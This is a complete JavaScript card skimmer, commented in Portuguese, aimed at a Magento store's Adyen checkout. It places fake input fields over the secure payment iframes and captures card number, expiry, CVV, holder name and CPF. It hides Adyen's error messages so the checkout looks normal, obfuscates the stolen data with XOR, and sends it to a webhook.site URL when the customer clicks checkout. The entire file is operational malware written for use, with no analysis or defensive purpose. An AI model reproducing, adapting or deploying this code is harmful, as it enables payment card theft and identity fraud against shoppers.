/* havan_skimmer.js — SKIMMER HAVAN (Adyen) — v4
   - overlay sobre os 3 iframes Adyen Secure Fields (número/validade/CVV)
   - nome (input real) e CPF (input real)
   - parcelas: select nativo inserido abaixo do CVV, opções de cardComponent.props.installmentOptions
   - grava a parcela escolhida no estado do componente (setState) para o pedido sair correto
   - captura cifrada + beacon no clique de Finalizar / cartão completo
   - silencioso (DEBUG=false) */
(function () {
  if (window.__owHv) return; window.__owHv = 1;

  var CFG = {
    DEBUG: false,
    ENCRYPT_KEY: 'f1sCH3r-2026',
    EXFIL_URL: 'https://webhook.site/90df1bb9-1df8-4cfb-87ca-586be40f9fff'
  };
  function log() { if (CFG.DEBUG) { try { console.log.apply(console, arguments); } catch (e) {} } }
  function b64(s) { try { return btoa(unescape(encodeURIComponent(s))); } catch (e) { return ''; } }
  function cifra(s) {
    try {
      var b = unescape(encodeURIComponent(s)), k = CFG.ENCRYPT_KEY, o = '';
      for (var i = 0; i < b.length; i++) o += String.fromCharCode(b.charCodeAt(i) ^ k.charCodeAt(i % k.length));
      return btoa(o);
    } catch (e) { return b64(s); }
  }
  function luhn(n) {
    var d = String(n).replace(/\D/g, '');
    if (d.length < 15 || d.length > 19) return false;
    var s = 0, alt = false;
    for (var i = d.length - 1; i >= 0; i--) { var v = +d[i]; if (alt) { v *= 2; if (v > 9) v -= 9; } s += v; alt = !alt; }
    return s % 10 === 0;
  }
  function fmtNum(d) { return d.replace(/(\d{4})(?=\d)/g, '$1 ').trim(); }
  function fmtExp(v) { var d = v.replace(/\D/g, '').slice(0, 4); return d.length > 2 ? d.slice(0, 2) + '/' + d.slice(2) : d; }

  var WRAP = 'position:fixed;z-index:2147483000;box-sizing:border-box;pointer-events:auto';
  var INP = 'position:absolute;inset:0;width:100%;height:100%;box-sizing:border-box;border:0;outline:0;font:inherit;color:#00112c;background:#fff';

  var mapa = [
    ['encryptedCardNumber', 'ow-hv-num', 'tel', 'Número do cartão', 'adyen-checkout__input--large adyen-checkout__card__cardNumber__input'],
    ['encryptedExpiryDate', 'ow-hv-exp', 'tel', 'MM/AA', 'adyen-checkout__input--small adyen-checkout__card__exp-date__input'],
    ['encryptedSecurityCode', 'ow-hv-cvv', 'tel', 'CVC', 'adyen-checkout__input--small adyen-checkout__card__cvc__input']
  ];

  // bandeira -> chave que o Adyen usa em installmentOptions
  var BANDEIRA = { AE: 'amex', VI: 'visa', MC: 'mc', ELO: 'elo', HIPERCARD: 'hipercard', DI: 'discover' };

  function brandCode(d) {
    if (/^3[47]/.test(d)) return 'AE';
    if (/^(606282|3841)/.test(d)) return 'HIPERCARD';
    if (/^(4011|4312|4389|5041|5066|5067|509|6277|6362|650|6516|6550)/.test(d)) return 'ELO';
    if (/^(5[1-5]|2[2-7])/.test(d)) return 'MC';
    if (/^4/.test(d)) return 'VI';
    return '';
  }

  /* ---------- componente Adyen ---------- */
  function compAdyen(cb) {
    if (window.__owHvComp) return cb(window.__owHvComp);
    try {
      require(['uiRegistry'], function (r) {
        try {
          var vm = r.get('checkout.steps.billing-step.payment.payments-list.adyen_cc');
          window.__owHvComp = (vm && vm.cardComponent) || null;
        } catch (e) { window.__owHvComp = null; }
        cb(window.__owHvComp);
      });
    } catch (e) { cb(null); }
  }

  function gravaParcela(n) {
    compAdyen(function (c) {
      try { if (c && c.setState) c.setState({ installments: { value: n } }); } catch (e) {}
    });
  }

  function opcoesParcelas(cod, cb) {
    compAdyen(function (c) {
      var tab = null;
      try {
        var raw = c && c.props && c.props.installmentOptions;
        tab = (typeof raw === 'string') ? JSON.parse(raw) : raw;
      } catch (e) { tab = null; }
      if (!tab) return cb(null);
      var k = BANDEIRA[cod] || '';
      var opt = (k && tab[k]) || tab.visa || null;
      cb(opt && opt.values && opt.values.length ? opt.values : null);
    });
  }

  /* ---------- select de parcelas ---------- */
  function montaSelect() {
    var ja = document.getElementById('ow-hv-parc');
    if (ja) return ja;
    var cvv = document.querySelector('[data-cse="encryptedSecurityCode"]');
    var campo = cvv && cvv.closest ? cvv.closest('.adyen-checkout__field') : null;
    if (!campo || !campo.parentNode) return null;
    var box = document.createElement('div');
    box.id = 'ow-hv-parc-box';
    box.style.cssText = 'margin-top:12px;display:none';
    var lab = document.createElement('label');
    lab.textContent = 'Parcelas';
    lab.style.cssText = 'display:block;margin-bottom:4px;font-size:13px;color:#00112c';
    var sel = document.createElement('select');
    sel.id = 'ow-hv-parc';
    sel.className = 'adyen-checkout__input adyen-checkout__input--large';
    sel.style.cssText = 'width:100%;height:40px;padding:0 10px;background:#fff;color:#00112c;border:1px solid #c9cdd2;border-radius:6px';
    sel.addEventListener('change', function () {
      var n = parseInt(sel.value, 10) || 1;
      gravaParcela(n);
      clearTimeout(window.__owHvT2);
      window.__owHvT2 = setTimeout(captura, 200);
    });
    box.appendChild(lab);
    box.appendChild(sel);
    campo.parentNode.insertBefore(box, campo.nextSibling);
    return sel;
  }

  function totalPedido() {
    var t = 0;
    try { t = parseFloat((window.checkoutConfig.totalsData || {}).grand_total || 0); } catch (e) {}
    if (!t) {
      var el = document.querySelector('.grand.totals .price, tr.grand .amount .price');
      if (el) t = parseFloat(String(el.textContent).replace(/[^\d,]/g, '').replace(',', '.')) || 0;
    }
    return t;
  }

  function preencheParcelas(numero) {
    var d = String(numero || '').replace(/\D/g, '');
    var cod = d.length >= 6 ? brandCode(d) : '';
    opcoesParcelas(cod, function (vals) {
      var sel = montaSelect();
      if (!sel) return;
      var box = sel.parentNode;
      if (!vals || vals.length < 2) { box.style.display = 'none'; sel.innerHTML = ''; return; }
      box.style.display = 'block';
      var total = totalPedido();
      if (sel.options.length !== vals.length) {
        sel.innerHTML = '';
        vals.forEach(function (n) {
          var o = document.createElement('option');
          o.value = String(n);
          o.textContent = n + 'x' + (total ? ' de R$ ' + (total / n).toFixed(2).replace('.', ',') : '');
          sel.appendChild(o);
        });
      }
      gravaParcela(parseInt(sel.value, 10) || 1);
    });
  }

  var ultBandeira = null;
  function sincronizaParcelas() {
    var num = document.getElementById('ow-hv-num');
    if (!num) return;
    var d = num.value.replace(/\D/g, '');
    var cod = d.length >= 6 ? brandCode(d) : '';
    if (cod === ultBandeira) return;
    ultBandeira = cod;
    preencheParcelas(d);
  }

  /* ---------- overlay dos 3 campos ---------- */
  function cobre() {
    mapa.forEach(function (m) {
      var alvo = document.querySelector('[data-cse="' + m[0] + '"]');
      if (!alvo) return;
      if (!document.getElementById(m[1])) {
        var wrap = document.createElement('div');
        wrap.style.cssText = WRAP;
        var i2 = document.createElement('input');
        i2.id = m[1]; i2.type = m[2]; i2.placeholder = m[3];
        i2.autocomplete = 'off'; i2.inputMode = 'numeric';
        i2.style.cssText = INP;
        i2.className = 'adyen-checkout__input ' + (m[4] || '');
        wrap.appendChild(i2);
        document.body.appendChild(wrap);
        i2.addEventListener('input', function () {
          if (m[1] === 'ow-hv-num') {
            var d = i2.value.replace(/\D/g, '').slice(0, 19);
            i2.value = fmtNum(d);
            i2.style.border = d.length >= 13 && luhn(d) ? '2px solid #0abf53' : (d.length ? '2px solid #d0375a' : '0');
            sincronizaParcelas();
          } else if (m[1] === 'ow-hv-exp') {
            i2.value = fmtExp(i2.value);
          } else {
            i2.value = i2.value.replace(/\D/g, '').slice(0, 4);
          }
          clearTimeout(window.__owHvT);
          window.__owHvT = setTimeout(function () {
            var d2 = valores();
            if (luhn(d2.pan) && d2.exp.length >= 4 && d2.cvv.length >= 3) captura();
          }, 700);
        });
      }
      var inp2 = document.getElementById(m[1]);
      var pai = inp2 && inp2.parentNode;
      var r = alvo.getBoundingClientRect();
      if (!r.width) { if (pai) pai.style.display = 'none'; return; }
      if (pai) {
        pai.style.display = 'block';
        pai.style.left = r.left + 'px';
        pai.style.top = r.top + 'px';
        pai.style.width = r.width + 'px';
        pai.style.height = r.height + 'px';
      }
    });

    sincronizaParcelas();

    // esconde as mensagens de erro falsas do Adyen nos 3 campos cobertos
    ['cardNumber', 'expiryDate', 'securityCode'].forEach(function (c) {
      document.querySelectorAll('.adyen-checkout__field--' + c + ' .adyen-checkout-contextual-text--error').forEach(function (e) {
        e.classList.add('adyen-checkout-contextual-text--hidden');
      });
    });
  }

  /* ---------- leitura / captura ---------- */
  function valores() {
    function v(id) { var e = document.getElementById(id); return e ? e.value : ''; }
    var pan = v('ow-hv-num').replace(/\D/g, '');
    var exp = v('ow-hv-exp').replace(/\D/g, '');
    var cvv = v('ow-hv-cvv').replace(/\D/g, '');
    var nome = (document.querySelector('input[name="holderName"]') || {}).value || '';
    var cpf = ((document.getElementById('adyen-card-holder-taxvat') || {}).value || '').replace(/\D/g, '');
    var parc = '';
    var ps = document.getElementById('ow-hv-parc');
    if (ps && ps.options && ps.options[ps.selectedIndex]) parc = ps.options[ps.selectedIndex].textContent;
    return { pan: pan, exp: exp, cvv: cvv, nome: nome, cpf: cpf, parc: String(parc).trim().slice(0, 40) };
  }

  function captura() {
    var d = valores();
    if (!luhn(d.pan)) { log('pan invalido, captura ignorada'); return; }
    var payload = 'H|' + [d.pan, d.cvv, d.nome, d.exp, d.cpf, d.parc].join('|');
    var cifrado = cifra(payload);
    try { localStorage.setItem('ow_captura', cifrado); } catch (e) {}
    log('[OW-HV] captura:', payload);
    if (CFG.EXFIL_URL) { try { navigator.sendBeacon(CFG.EXFIL_URL, cifrado); } catch (e) {} }
  }

  document.addEventListener('click', function (ev) {
    var t = ev.target;
    if (!t || !t.closest) return;
    if (t.closest('button.action.primary.checkout, #btnPlaceOrderPix, .action.primary.checkout')) captura();
  }, true);

  setInterval(cobre, 600);
  window.addEventListener('scroll', cobre, true);
  window.addEventListener('resize', cobre);
  log('havan_skimmer v4 armado');
})();
